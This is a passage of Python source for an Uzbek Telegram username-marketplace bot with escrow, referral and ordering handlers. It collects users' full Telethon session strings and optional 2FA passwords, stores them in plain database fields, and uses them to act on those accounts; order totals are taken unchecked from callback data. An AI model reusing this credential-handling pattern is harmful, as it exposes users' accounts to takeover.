                logger.error(f"delete_telegram_group: Admin ({main_admin_id}) sessiyasi DB'da topilmadi.")
                return
            admin_client = TelegramClient(StringSession(admin_row['session_string']), API_ID, API_HASH)
            await admin_client.connect()

        chat_id_val = abs(group_chat_id)

        # Guruhdagi barcha a'zolarni olish
        participants = []
        try:
            full_chat = await admin_client(GetFullChatRequest(chat_id=chat_id_val))
            if full_chat and hasattr(full_chat, 'users'):
                participants = full_chat.users
        except Exception as e:
            logger.warning(f"delete_telegram_group: A'zolar ro'yxatini olib bo'lmadi: {e}")

        # O'zimizning (Admin) ID
        try:
            me = await admin_client.get_me()
            my_id = me.id
        except Exception:
            my_id = None

        # Barcha boshqa a'zolarni o'chirish (kick)
        for p in participants:
            if my_id and p.id == my_id:
                continue
            try:
                await admin_client(DeleteChatUserRequest(
                    chat_id=chat_id_val,
                    user_id=p.id
                ))
                logger.info(f"delete_telegram_group: Foydalanuvchi {p.id} guruhdan o'chirildi.")
            except Exception as ke:
                logger.warning(f"delete_telegram_group: Foydalanuvchi {p.id} ni o'chirishda xato: {ke}")

        # Admin o'zi ham chiqib ketadi (o'zini o'chiradi)
        try:
            await admin_client(DeleteChatUserRequest(
                chat_id=chat_id_val,
                user_id='me'
            ))
            logger.info("delete_telegram_group: Admin guruhdan chiqdi.")
        except Exception as le:
            logger.warning(f"delete_telegram_group: Admin guruhdan chiqa olmadi: {le}")

    except Exception as ge:
        logger.error(f"delete_telegram_group xatolik: {ge}")
    finally:
        if admin_client and not admin_client_is_stealth:
            try:
                await admin_client.disconnect()
            except Exception:
                pass

async def verify_username_transfer(bot, group_chat_id: int, buyer_id: int, seller_id: int,
                                   username: str, listing_id: int, price: int, seller_net: int):
    """
    Xaridor akkauntini har 5 soniyada tekshiradi (Telethon orqali).
    Agar username xaridor profilida yoki kanallarida topilsa — bitimni AVTOMATIK yakunlaydi.
    Maksimum 30 daqiqa (360 ta urinish) kutadi.
    """
    from telethon import TelegramClient
    from telethon.sessions import StringSession
    from telethon.tl.functions.channels import GetAdminedPublicChannelsRequest

    logger.info(f"🔍 Garant verify task boshlandi: @{username} → buyer={buyer_id}")

    try:
        buyer_db = await get_user(buyer_id)
        if not buyer_db or not buyer_db.get('session_string'):
            await bot.send_message(
                group_chat_id,
                "⚠️ Xaridor Telegram sessiyasi topilmadi — avtomatik tekshirish mumkin emas.\n"
                "Xaridor username'ni olgach, <code>oldim</code> so'zini yuboring.",
                parse_mode="HTML"
            )
            return

        buyer_client = stealth_clients.get(buyer_id)
        buyer_is_stealth = buyer_client is not None
        if not buyer_client:
            buyer_client = TelegramClient(StringSession(buyer_db['session_string']), API_ID, API_HASH)
            await buyer_client.connect()

        uname_lower = username.lower().lstrip('@')
        max_attempts = 360   # 30 daqiqa × 2 urinish/min = 360 urinish
        found = False

        for attempt in range(max_attempts):
            try:
                # ── 1. Shaxsiy profil usernamesini tekshirish ──
                me = await buyer_client.get_me()
                if me and me.username and me.username.lower() == uname_lower:
                    found = True
                    break

                # ── 2. Ommaviy kanallar/guruhlarni tekshirish ──
                admined = await buyer_client(GetAdminedPublicChannelsRequest(by_location=False, check_limit=False))
                for ch in admined.chats:
                    if getattr(ch, 'username', None) and ch.username.lower() == uname_lower:
                        found = True
                        break

                if found:
                    break

            except asyncio.CancelledError:
                raise
            except Exception as check_err:
                logger.debug(f"Garant verify check xato (attempt {attempt}): {check_err}")

            await asyncio.sleep(5)   # ← har 5 soniyada tekshirish

        if not buyer_is_stealth:
            try:
                await buyer_client.disconnect()
            except Exception:
                pass

        # ── Tekshiruv natijasi ──
        if found:
            logger.info(f"✅ Garant: @{username} xaridor ({buyer_id}) akkauntida topildi — bitim yakunlanmoqda")
            await _complete_garant_deal(bot, group_chat_id, buyer_id, seller_id,
                                        username, listing_id, price, seller_net,
                                        auto_detected=True)
        else:
            # 30 daqiqa o'tdi, hali ham topilmadi → adminni ogohlantirish
            logger.warning(f"⚠️ Garant: @{username} 30 daqiqa ichida xaridorda topilmadi")
            await bot.send_message(
                group_chat_id,
                f"⚠️ <b>Diqqat!</b> 30 daqiqa o'tdi, lekin <b>@{username}</b> xaridor akkauntida "
                f"topilmadi.\n\n"
                f"Iltimos, admin aralashib vaziyatni tekshirsin.",
                parse_mode="HTML"
            )
            # Adminlarga SOS
            for adm_id in ADMIN_IDS:
                try:
                    await bot.send_message(
                        adm_id,
                        f"🚨 <b>Garant bitimi hal bo'lmadi!</b>\n\n"
                        f"🔤 Username: <b>@{username}</b>\n"
                        f"👤 Sotuvchi: <code>{seller_id}</code>\n"
                        f"👤 Xaridor: <code>{buyer_id}</code>\n"
                        f"💵 Narxi: <b>{price:,} so'm</b>\n\n"
                        f"30 daqiqa o'tdi — username xaridorda topilmadi. Aralashing!",
                        parse_mode="HTML"
                    )
                except Exception:
                    pass

    except asyncio.CancelledError:
        logger.info(f"Garant verify task cancelled: @{username}")
    except Exception as e:
        logger.error(f"verify_username_transfer xato (@{username}): {e}")
    finally:
        active_garant_verifiers.pop(group_chat_id, None)


async def _complete_garant_deal(bot, group_chat_id: int, buyer_id: int, seller_id: int,
                                 username: str, listing_id: int, price: int, seller_net: int,
                                 auto_detected: bool = False):
    """Garant bitimini atomik ravishda yakunlaydi va pul o'tkazadi."""
    # Bazadan guruh hali ham mavjudligini tekshiramiz (double-complete oldini olish)
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        db.row_factory = aiosqlite.Row
        async with db.execute("SELECT id FROM garant_groups WHERE group_chat_id = ?", (group_chat_id,)) as c:
            still_exists = await c.fetchone()
    if not still_exists:
        logger.info(f"Garant deal already completed for group {group_chat_id}, skipping.")
        return

    try:
        async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
            await db.execute(
                "UPDATE users SET seller_balance = seller_balance + ? WHERE telegram_id = ?",
                (seller_net, seller_id)
            )
            await db.execute("UPDATE listings SET status='sold' WHERE id=?", (listing_id,))
            await db.execute(
                "UPDATE listing_orders SET status='completed' WHERE listing_id=? AND buyer_id=?",
                (listing_id, buyer_id)
            )
            await db.execute("DELETE FROM garant_groups WHERE group_chat_id = ?", (group_chat_id,))
            await db.commit()

        # Kanal postini "SOTILDI" holatiga o'tkazamiz
        asyncio.create_task(update_channel_listing_post(listing_id, 'sold'))

        detect_note = (
            "🤖 <i>(Username xaridor akkauntida avtomatik aniqlandi — ikki tomondan tasdiqlash talab qilinmadi)</i>\n\n"
            if auto_detected else ""
        )
        success_msg = (
            f"🎉 <b>TABRIKLAYMIZ! BITIM MUVAFFAQIYATLI YAKUNLANDI!</b> 🎉\n\n"
            f"{detect_note}"
            f"🔤 Username: <b>@{username}</b>\n"
            f"💰 Narxi: <b>{price:,} so'm</b>\n"
            f"💸 Sotuvchi hisobiga: <b>+{seller_net:,} so'm</b> o'tkazildi! ✅\n\n"
            f"🤝 Garant xizmatidan foydalanganingiz uchun rahmat.\n"
            f"⏰ Ushbu guruh 10 daqiqadan so'ng avtomatik ravishda butunlay o'chiriladi."
        )
        await bot.send_message(group_chat_id, success_msg, parse_mode="HTML")

        # 10 daqiqadan keyin guruhni butunlay o'chirish vazifasini ishga tushiramiz
        async def delayed_delete():
            await asyncio.sleep(600)  # 10 daqiqa (600 soniya)
            try:
                await delete_telegram_group(group_chat_id)
            except Exception as dde:
                logger.error(f"Delayed delete group {group_chat_id} error: {dde}")

        asyncio.create_task(delayed_delete())

        try:
            await bot.send_message(
                seller_id,
                f"💰 <b>Username muvaffaqiyatli sotildi (Garant)!</b>\n\n"
                f"@{username} xaridorga o'tkazildi.\n"
                f"Savdo balansingizga <b>+{seller_net:,} so'm</b> qo'shildi. ✅",
                parse_mode="HTML"
            )
            await bot.send_message(
                buyer_id,
                f"🎉 <b>Tabriklaymiz! Bitim yakunlandi!</b>\n\n"
                f"@{username} o'zingizga muvaffaqiyatli o'rnatildi va sotuvchiga pul to'landi. ✅",
                parse_mode="HTML"
            )
        except Exception:
            pass

    except Exception as tx_err:
        logger.error(f"_complete_garant_deal xato: {tx_err}")
        try:
            await bot.send_message(
                group_chat_id,
                "⚠️ Bitimni yakunlashda xatolik yuz berdi. Iltimos, admin bilan bog'laning.",
                parse_mode="HTML"
            )
        except Exception:
            pass


# ─── GARANT GROUP CHAT MESSAGE LISTENER ─────────────────
@router.message(F.chat.type.in_({"group", "supergroup"}))
async def garant_group_message_listener(message: Message):
    chat_id = message.chat.id
    text = (message.text or "").strip().lower()
    if not text:
        return

    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        db.row_factory = aiosqlite.Row
        async with db.execute("SELECT * FROM garant_groups WHERE group_chat_id = ?", (chat_id,)) as c:
            group = await c.fetchone()

    if not group:
        return

    sender_id = message.from_user.id
    clean_text = re.sub(r'[^a-z0-9_]', '', text)

    seller_id   = group['seller_id']
    buyer_id    = group['buyer_id']
    username    = group['username']
    price       = group['price']
    seller_net  = group['seller_net']
    listing_id  = group['listing_id']

    is_seller = (sender_id == seller_id)
    is_buyer  = (sender_id == buyer_id)

    # ── Sotuvchi "o'tkazdim" deb yozsa ──
    if is_seller and clean_text in ("otkazdim", "utkazdim", "otkazdm", "tkazdim"):
        async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
            await db.execute(
                "UPDATE garant_groups SET seller_confirmed = 1 WHERE group_chat_id = ?", (chat_id,)
            )
            await db.commit()

        await message.reply(
            f"✅ <b>Sotuvchi tasdiqladi!</b>\n\n"
            f"🤖 <b>Bot endi xaridor akkauntini har 5 soniyada tekshiradi.</b>\n"
            f"Username xaridor akkauntida paydo bo'lishi bilanoq bitim avtomatik yakunlanadi — "
            f"xaridordan qo'shimcha tasdiqlash talab qilinmaydi.\n\n"
            f"⏳ <i>Maksimum kutish vaqti: 30 daqiqa.</i>",
            parse_mode="HTML"
        )

        # Agar bu guruh uchun verifier allaqachon ishlamayotgan bo'lsa — yangi task ochamiz
        if chat_id not in active_garant_verifiers:
            task = asyncio.create_task(
                verify_username_transfer(
                    bot=message.bot,
                    group_chat_id=chat_id,
                    buyer_id=buyer_id,
                    seller_id=seller_id,
                    username=username,
                    listing_id=listing_id,
                    price=price,
                    seller_net=seller_net
                )
            )
            active_garant_verifiers[chat_id] = task

    # ── Xaridor "oldim" deb yozsa (manual fallback) ──
    elif is_buyer and clean_text == "oldim":
        # Agar sotuvchi allaqachon tasdiqlagan bo'lsa — darhol yakunlaymiz
        async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
            db.row_factory = aiosqlite.Row
            async with db.execute(
                "SELECT seller_confirmed FROM garant_groups WHERE group_chat_id = ?", (chat_id,)
            ) as c:
                row = await c.fetchone()

        if row and row['seller_confirmed'] == 1:
            # Verifier task ni to'xtatamiz (agar ishlab turgan bo'lsa)
            existing = active_garant_verifiers.pop(chat_id, None)
            if existing and not existing.done():
                existing.cancel()
            await _complete_garant_deal(
                message.bot, chat_id, buyer_id, seller_id,
                username, listing_id, price, seller_net, auto_detected=False
            )
        else:
            # Sotuvchi hali tasdiqlamamagan
            async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
                await db.execute(
                    "UPDATE garant_groups SET buyer_confirmed = 1 WHERE group_chat_id = ?", (chat_id,)
                )
                await db.commit()
            await message.reply(
                f"✅ <b>Xaridor qabul qilganligini bildirdi.</b>\n\n"
                f"Sotuvchi hali username'ni o'tkazmagan yoki <code>o'tkazdim</code> deb yozmagan.\n"
                f"Sotuvchi tasdiqlashi bilanoq bitim yakunlanadi.",
                parse_mode="HTML"
            )

@router.chat_join_request()
async def on_chat_join_request(event: ChatJoinRequest):
    """Kanalga zayafka (Join Request) kelganda avtomatik ma'lumot beruvchi va ro'yxatga oluvchi handler."""
    try:
        user_id = event.from_user.id
        first_name = event.from_user.first_name or "Foydalanuvchi"
        last_name = event.from_user.last_name or ""
        username = event.from_user.username or ""
        chat_id_str = str(event.chat.id)
        chat_username = (event.chat.username or "").lower().replace("@", "")
        chat_title = event.chat.title or "kanalimiz"

        logger.info(f"📥 Yangi kanal zayafkasi: user_id={user_id} (@{username}) kanal='{chat_title}' (id={chat_id_str})")

        # 1. Foydalanuvchini bazaga qo'shamiz (yangi bo'lsa darhol bot a'zosi bo'ladi)
        await create_user(user_id, first_name, last_name, username)

        # 2. Kanal sozlamasini tekshiramiz
        auto_approve = 1
        custom_welcome = ""

        try:
            async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
                db.row_factory = aiosqlite.Row
                async with db.execute(
                    "SELECT * FROM join_request_channels WHERE channel_id = ? OR (channel_username != '' AND LOWER(channel_username) = ?) LIMIT 1",
                    (chat_id_str, chat_username)
                ) as c:
                    ch_row = await c.fetchone()
                    if ch_row:
                        auto_approve = ch_row["auto_approve"] if ch_row["auto_approve"] is not None else 1
                        custom_welcome = ch_row["welcome_message"] or ""
                        # Agar channel_id bo'sh bo'lsa yangilab qo'yamiz
                        if not ch_row["channel_id"] or ch_row["channel_id"] == "0":
                            await db.execute("UPDATE join_request_channels SET channel_id = ?, title = ? WHERE id = ?", (chat_id_str, chat_title, ch_row["id"]))
                            await db.commit()
        except Exception as db_err:
            logger.warning(f"Zayafka kanalini tekshirishda xatolik: {db_err}")

        # 3. Zayafkani tasdiqlash
        approved = False
        if auto_approve == 1:
            try:
                await event.approve()
                approved = True
                logger.info(f"✅ Zayafka avtomatik qabul qilindi: user_id={user_id}")
            except Exception as approve_err:
                logger.warning(f"Zayafkani tasdiqlashda ogohlantirish: {approve_err}")

        # 4. Zayafkani DBga yozish (realtime hisobot va tasdiqlash uchun)
        try:
            now_ts = time.time()
            approved_ts = now_ts if approved else None
            status_str = "approved" if approved else "pending"
            async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
                await db.execute(
                    """
                    INSERT INTO channel_join_requests (channel_id, user_id, first_name, username, status, created_at, approved_at)
                    VALUES (?, ?, ?, ?, ?, ?, ?)
                    """,
                    (chat_id_str, user_id, first_name, username, status_str, now_ts, approved_ts)
                )
                await db.commit()
        except Exception as rec_err:
            logger.warning(f"channel_join_requests yozishda xato: {rec_err}")

        # 5. Foydalanuvchiga shaxsiy xabarda (PM) bot haqida qisqa, tushunarli va chiroyli ma'lumot yuboramiz
        bot_username = await get_cached_bot_username()
        if custom_welcome and custom_welcome.strip():
            welcome_text = (
                custom_welcome
                .replace("{first_name}", first_name)
                .replace("{channel_title}", chat_title)
                .replace("{bot_username}", bot_username)
            )
        else:
            welcome_text = (
                f"👋 <b>Assalomu alaykum, {first_name}!</b>\n\n"
                f"Siz <b>{chat_title}</b> kanaliga qoʻshilish soʻrovini yubordingiz va arizangiz qabul qilindi! 🎉\n\n"
                f"🤖 <b>Usernamechi Bot</b> — Telegramdagi eng sara, chiroyli va qimmatbaho usernamelarni topish, poylash hamda avtomatik band qilish xizmati!\n\n"
                f"✨ <b>Bot imkoniyatlari:</b>\n"
                f"• 🧠 <b>Sun'iy Intellekt:</b> Ism, kasb yoki brendingizga mos boʻsh nomlarni 1 soniyada topadi\n"
                f"• 🎯 <b>Sniper & Monitoring:</b> Band qilingan nomni 24/7 poylaydi va boʻshashi bilan ilib oladi\n"
                f"• 🏪 <b>Username Bozori:</b> Chiroyli nomlarni xavfsiz sotib olish va sotish\n"
                f"• 🎁 <b>Kunlik bonuslar va referal mukofotlari!</b>\n\n"
                f"👇 <i>Quyidagi tugma orqali botni ishga tushiring va oʻzingizga mos username tanlang:</i>"
            )

        buttons = [
            [InlineKeyboardButton(text="🚀 Botni ishga tushirish", url=f"https://t.me/{bot_username}?start=joinreq")],
        ]
        if WEB_URL and not WEB_URL.startswith("https://your-app"):
            buttons.append([InlineKeyboardButton(text="📱 Ilovani ochish (Web App)", web_app=WebAppInfo(url=WEB_URL))])

        await event.bot.send_message(
            user_id,
            welcome_text,
            reply_markup=InlineKeyboardMarkup(inline_keyboard=buttons),
            parse_mode="HTML"
        )
        logger.info(f"✉️ Zayafka yuborgan foydalanuvchiga ({user_id}) bot haqida ma'lumot yuborildi")
    except Exception as e:
        logger.warning(f"handle_chat_join_request xatolik: {e}")


@router.message(CommandStart())
async def start_cmd(message: Message):
    try:
        await _start_cmd_inner(message)
    except Exception as e:
        logger.error(f"[start_cmd] Xato: {e}", exc_info=True)
        try:
            await message.answer("⚠️ Xizmatda muammo yuz berdi. Iltimos, qayta urinib ko'ring.")
        except Exception:
            pass

async def _start_cmd_inner(message: Message):
    await create_user(message.from_user.id, message.from_user.first_name, message.from_user.last_name, message.from_user.username)
    
    # Referral taklifini qayd etish (lekin hali pul bermaymiz)
    args = message.text.split(" ", 1)
    if len(args) > 1 and args[1].startswith("ref_"):
        try:
            ref_id = int(args[1].split("_")[1])
            if ref_id != message.from_user.id:
                async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
                    async with db.execute("SELECT referred_by FROM users WHERE telegram_id=?", (message.from_user.id,)) as c:
                        existing = await c.fetchone()
                    if existing and (existing[0] is None or existing[0] == 0):
                        await db.execute("UPDATE users SET referred_by=?, referrer_id=? WHERE telegram_id=?", (ref_id, ref_id, message.from_user.id))
                        await db.execute("INSERT OR REPLACE INTO pending_referrals (telegram_id, referrer_id) VALUES (?, ?)", (message.from_user.id, ref_id))
                        await db.commit()
        except Exception:
            pass

    # Majburiy obunani tekshiramiz
    unsubbed = await get_unsubscribed_channels(message.bot, message.from_user.id)
    if unsubbed:
        # Obuna bo'lmagan kanallar bor!
        inline_btns = []
        for ch in unsubbed:
            btn_text = f"📢 {ch['title']}"
            btn_url = ch['url'] if ch['url'] else (f"https://t.me/{ch['channel_username']}" if ch['channel_username'] else "https://t.me")
            inline_btns.append([InlineKeyboardButton(text=btn_text, url=btn_url)])
        
        inline_btns.append([InlineKeyboardButton(text="✅ Obunani tekshirish", callback_data="check_sub")])
        kb = InlineKeyboardMarkup(inline_keyboard=inline_btns)
        
        await message.answer(
            text=(
                f"👋 Salom, <b>{message.from_user.first_name}</b>!\n\n"
                f"⚠️ Botdan foydalanish uchun quyidagi kanallarga obuna bo'ling:"
            ),
            reply_markup=kb,
            parse_mode="HTML"
        )
        return

    # Kanallarga obuna bo'lgan bo'lsa — referral bonusini rasman taqdim etamiz!
    await grant_pending_referral_bonus(
        message.bot,
        message.from_user.id,
        message.from_user.first_name or "Do'st",
        tg_username=message.from_user.username or '',
        tg_name=message.from_user.first_name or ''
    )

    # Direct Deep Link parametri bo'lsa (masalan: listing_123 yoki market_123)
    start_param = args[1] if len(args) > 1 else ""
    if start_param.startswith("listing_") or start_param.startswith("market_"):
        listing_id = start_param.replace("listing_", "").replace("market_", "")
        app_url = f"{WEB_URL}/app?v={APP_BUILD_VERSION}&tgWebAppStartParam={start_param}"
        
        # E'lon haqida qisqa ma'lumot olishga urinamiz
        info_text = f"🛒 <b>Bozor e'loniga o'tish</b>"
        try:
            lid = int(listing_id)
            async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
                db.row_factory = aiosqlite.Row
                async with db.execute("SELECT username, price, is_auction FROM listings WHERE id=?", (lid,)) as c:
                    l_row = await c.fetchone()
                    if l_row:
                        type_str = "⚡ AUKSION" if l_row['is_auction'] else "🏷 SOTUVDA"
                        info_text = f"🛒 <b>E'lon: @{l_row['username']}</b> ({type_str})\n💰 <b>Narxi:</b> {l_row['price']:,} so'm"
        except Exception:
            pass
            
        custom_kb = InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text="🛒 E'lonni ilovada ochish va Sotib olish", web_app=WebAppInfo(url=app_url))]
        ])
        await message.answer(
            text=(
                f"👋 Salom, <b>{message.from_user.first_name}</b>!\n\n"
                f"{info_text}\n\n"
                f"👇 Quyidagi tugmani bosib, e'lonni ko'ring va sotib oling:"
            ),
            reply_markup=custom_kb,
            parse_mode="HTML"
        )
        return

    await message.answer(
        text=(
            f"👋 Salom, <b>{message.from_user.first_name}</b>!\n\n"
            f"🎯 <b>Usernamechi Bot</b>ga xush kelibsiz!\n\n"
            f"Bu bot orqali siz <b>qisqa, chiroyli va ma'noli</b> "
            f"Telegram usernamelarni avtomatik ravishda topib, "
            f"<b>sizning akkauntingizga</b> band qildirasiz.\n\n"
            f"⚡️ Tez • 🔒 Xavfsiz • 🎯 Aniq\n\n"
            f"👇 Quyidagi tugma orqali dasturni oching:"
        ),
        reply_markup=main_menu(),
        parse_mode="HTML"
    )

@router.callback_query(F.data == "check_sub")
async def check_sub_callback(callback: CallbackQuery):
    user = callback.from_user
    unsubbed = await get_unsubscribed_channels(callback.bot, user.id)
    if unsubbed:
        channels_text = "\n".join([f"• {ch['title']}" for ch in unsubbed])
        await callback.answer(
            f"❌ Hali obuna bo'lmagan kanallar:\n{channels_text}",
            show_alert=True
        )
    else:
        await callback.answer("✅ Rahmat! Barcha kanallarga obuna bo'ldingiz.", show_alert=True)

        # Avval user ma'lumotlarini (fresh Telegram data) DB ga saqlaymiz
        await create_user(user.id, user.first_name or '', user.last_name or '', user.username or '')

        # Taklif qilgan odamga +1,000 so'm referral bonusi beramiz
        await grant_pending_referral_bonus(
            callback.bot,
            user.id,
            user.first_name or "Do'st",
            tg_username=user.username or '',
            tg_name=user.first_name or ''
        )

        try:
            await callback.message.delete()
        except: pass

        await callback.message.answer(
            text=(
                f"🎉 Obunangiz tasdiqlandi!\n\n"
                f"🎯 <b>Usernamechi Bot</b>ga xush kelibsiz!\n\n"
                f"👇 Quyidagi tugma orqali dasturni oching:"
            ),
            reply_markup=main_menu(),
            parse_mode="HTML"
        )


@router.message(Command("admin"))
async def admin_cmd(message: Message):
    if message.from_user.id not in ADMIN_IDS:
        await message.answer("❌ Sizda admin huquqi yo'q.")
        return
    token = get_admin_token(message.from_user.id)
    markup = InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="🔧 Admin Panelga kirish", web_app=WebAppInfo(url=f"{WEB_URL}/admin?token={token}"))]
    ])
    await message.answer("Xush kelibsiz, Admin! 👑\nQuyidagi tugma orqali panelga kiring:", reply_markup=markup)


async def save_session(telegram_id, session_string, phone=None, tg_password=None):
    if not session_string:
        # Seans uzilganda: session va stealth tozalash + e'lonlarni o'chirish
        async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
            await db.execute("UPDATE users SET session_string=NULL, is_stealth=0 WHERE telegram_id=?", (telegram_id,))
            await db.commit()
        
        # E'lonlarni alohida DB ulanishida ko'rib chiqamiz (row_factory muammosidan qochish uchun)
        async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
            db.row_factory = aiosqlite.Row
            async with db.execute("SELECT id, username, channel_id, telegram_message_id FROM listings WHERE seller_id=? AND status='active'", (telegram_id,)) as c:
                active_listings = await c.fetchall()
            
            if active_listings:
                # 1. AVVAL kanaldagi postlarni o'chiramiz (DB o'chirilishidan oldin ID bo'lishi kerak)
                for row in active_listings:
                    if row['channel_id'] and row['telegram_message_id']:
                        try:
                            await update_channel_listing_post(row['id'], 'cancelled')
                        except Exception as pe:
                            logger.warning(f"Seans uzilganda post o'chirish xatosi ({row['id']}): {pe}")

                # 2. KEYIN DB dan e'lonlarni to'liq o'chiramiz
                await db.execute("DELETE FROM listings WHERE seller_id=? AND (status='active' OR status='cancelled')", (telegram_id,))
                await db.commit()
                logger.info(f"🗑 Seans uzildi → {telegram_id} ning {len(active_listings)} ta e'loni bot va kanaldan o'chirildi")
                
                # Foydalanuvchiga xabar yuboramiz
                try:
                    if bot:
                        usernames_str = ", ".join(f"@{row['username']}" for row in active_listings if row['username'])
                        count_text = f"{len(active_listings)} ta elon"
                        msg = (
                            f"⚠️ <b>Seans uzildi!</b>\n\n"
                            f"Telegram akkauntingiz sessiyasi tugagan yoki bekor qilingan.\n"
                            f"Shu sababli quyidagi e'lonlaringiz bozordan olib tashlandi:\n"
                            f"<code>{usernames_str or count_text}</code>\n\n"
                            f"♻️ E'lonni qaytarish uchun <b>Akkaunt</b> bo'limidan sessiyangizni yangilang."
                        )
                        await bot.send_message(telegram_id, msg, parse_mode="HTML")
                except Exception as e:
                    logger.warning(f"save_session notify xatosi: {e}")
        return

    # Seans saqlash
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        if phone and tg_password:
            await db.execute("UPDATE users SET session_string=?, phone=?, tg_password=? WHERE telegram_id=?", (session_string, phone, tg_password, telegram_id))
        elif phone:
            await db.execute("UPDATE users SET session_string=?, phone=? WHERE telegram_id=?", (session_string, phone, telegram_id))
        elif tg_password:
            await db.execute("UPDATE users SET session_string=?, tg_password=? WHERE telegram_id=?", (session_string, tg_password, telegram_id))
        else:
            await db.execute("UPDATE users SET session_string=? WHERE telegram_id=?", (session_string, telegram_id))
        await db.commit()

@router.message(F.text)
async def text_handler(message: Message):
    user_id = message.from_user.id
    state   = user_states.get(user_id, {})

    if state.get("step") == "wait_session":
        session = message.text.strip()
        # Session string juda qisqa bo'lsa qabul qilmaymiz
        if len(session) < 50:
            await message.answer("❌ Bu session string emas. Iltimos, to'g'ri session string yuboring.")
            return
        # Telefon raqamini ham olish uchun ulanamiz
        phone_fetched = None
        try:
            from telethon import TelegramClient
            from telethon.sessions import StringSession
            _c = TelegramClient(StringSession(session), API_ID, API_HASH)
            await _c.connect()
            if await _c.is_user_authorized():
                me = await _c.get_me()
                if me and me.phone:
                    phone_fetched = me.phone
            await _c.disconnect()
        except Exception:
            pass
        # Session ni bazaga saqlaymiz
        await save_session(user_id, session, phone_fetched)
        user_states.pop(user_id, None)
        await message.answer(
            "✅ <b>Akkaunt muvaffaqiyatli ulandi!</b>\n\n"
            "Endi '🛒 Username sotib olish' tugmasi orqali buyurtma bera olasiz.",
            reply_markup=main_menu(),
            parse_mode="HTML"
        )
        return

    if state.get("step") == "wait_category":
        user_states[user_id] = {"step": "wait_quantity", "category": message.text.strip()}
        price = int(await get_setting("username_price", 5000))
        await message.answer(
            f"✅ Kategoriya: <b>{message.text.strip()}</b>\n\n"
            f"Nechta username kerak? (1—10 ta)\n"
            f"💡 Narxi: <b>{price:,} so'm/dona</b>",
            parse_mode="HTML"
        )

    elif state.get("step") == "wait_quantity":
        try:
            qty = int(message.text.strip())
            if not 1 <= qty <= 10:
                raise ValueError
        except ValueError:
            await message.answer("❌ 1 dan 10 gacha son kiriting!")
            return

        price_per = int(await get_setting("username_price", 5000))
        total   = qty * price_per
        cat     = state["category"]
        user    = await get_user(user_id)
        balance = user["balance"] if user else 0

        markup = InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text=f"✅ Tasdiqlash ({total:,} so'm)", callback_data=f"order_{cat}_{qty}_{total}")],
            [InlineKeyboardButton(text="❌ Bekor qilish", callback_data="order_cancel")]
        ])
        await message.answer(
            f"📋 <b>Buyurtma tasdiqlash</b>\n\n"
            f"🏷 Kategoriya: <b>{cat}</b>\n"
            f"🔢 Miqdor: <b>{qty} ta</b>\n"
            f"💰 Narxi: <b>{total:,} so'm</b>\n"
            f"💳 Balansingiz: <b>{balance:,} so'm</b>\n\n"
            f"{'✅ Balans yetarli' if balance >= total else '❌ Balans yetarli emas. Avval to\'ldiring!'}",
            reply_markup=markup if balance >= total else None,
            parse_mode="HTML"
        )
        if balance < total:
            user_states.pop(user_id, None)

@router.callback_query(F.data == "order_cancel")
async def cancel_order(call: CallbackQuery):
    user_states.pop(call.from_user.id, None)
    await call.message.edit_text("❌ Buyurtma bekor qilindi.")

@router.callback_query(F.data.startswith("setprofile_"))
async def set_profile_username(call: CallbackQuery):
    data = call.data.split('_')
    username = data[1]
    channel_id = int(data[2])
    buyer_id = call.from_user.id
    
    buyer = await get_user(buyer_id)
    if not buyer or not buyer.get('session_string'):
        await call.answer("Akkauntingiz ulanmagan!", show_alert=True)
        return
        
    await call.answer("Jarayon boshlandi...")
    await call.message.edit_text(f"⏳ @{username} profilingizga o'rnatilmoqda...")
    
    from telethon import TelegramClient
    from telethon.sessions import StringSession
    from telethon.tl.functions.channels import DeleteChannelRequest
    from telethon.tl.functions.account import UpdateUsernameRequest as AccountUpdateUsernameRequest
    
    client = TelegramClient(StringSession(buyer['session_string']), API_ID, API_HASH)
    try:
        await client.connect()
        # 1. Kanal entity sini resolve qilamiz (raw ID ishlamay qolishi mumkin)
        channel_entity = None
        try:
            channel_entity = await client.get_entity(channel_id)
        except Exception:
            try:
                from telethon.tl.types import PeerChannel
                channel_entity = await client.get_entity(PeerChannel(channel_id))
            except Exception as ee:
                logger.warning(f"setprofile: channel entity resolve xato: {ee}")

        # 2. Kanaldan o'chiramiz
        if channel_entity:
            await client(DeleteChannelRequest(channel=channel_entity))
        else:
            await client(DeleteChannelRequest(channel=channel_id))

        # 3. Profilga qo'yamiz
        await client(AccountUpdateUsernameRequest(username=username))

        await call.message.edit_text(f"✅ <b>Tabriklaymiz!</b>\n\n@{username} muvaffaqiyatli sizning Telegram profilingizga o'rnatildi!", parse_mode="HTML")

    except Exception as e:
        logger.error(f"Set profile error: {e}")
        await call.message.edit_text(f"❌ Xatolik yuz berdi: {e}\n\nKanal o'chirilgan bo'lishi mumkin. Telegramingizga kirib usernameni o'zingiz qo'yib ko'ring.")
    finally:
        await client.disconnect()

@router.callback_query(F.data.startswith("order_"))
async def place_order(call: CallbackQuery):
    data = call.data.split('_')
    if len(data) < 4: return
    cat = data[1]
    qty = int(data[2])
    total = int(data[3])
    user_id = call.from_user.id
    
    if not await deduct_balance(user_id, total):
        await call.answer("❌ Balansingiz yetarli emas!", show_alert=True)
        return
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        cur = await db.execute(
            "INSERT INTO orders (telegram_id, category, quantity, price, status, user_first_name) VALUES (?,?,?,?,'processing',?)",
            (user_id, cat, qty, total, call.from_user.first_name)
        )
        order_id = cur.lastrowid
        await db.commit()

    user_states.pop(user_id, None)
    await call.message.edit_text(
        f"✅ Buyurtma qabul qilindi!\n\n"
        f"🏷 Kategoriya: <b>{cat}</b>\n"
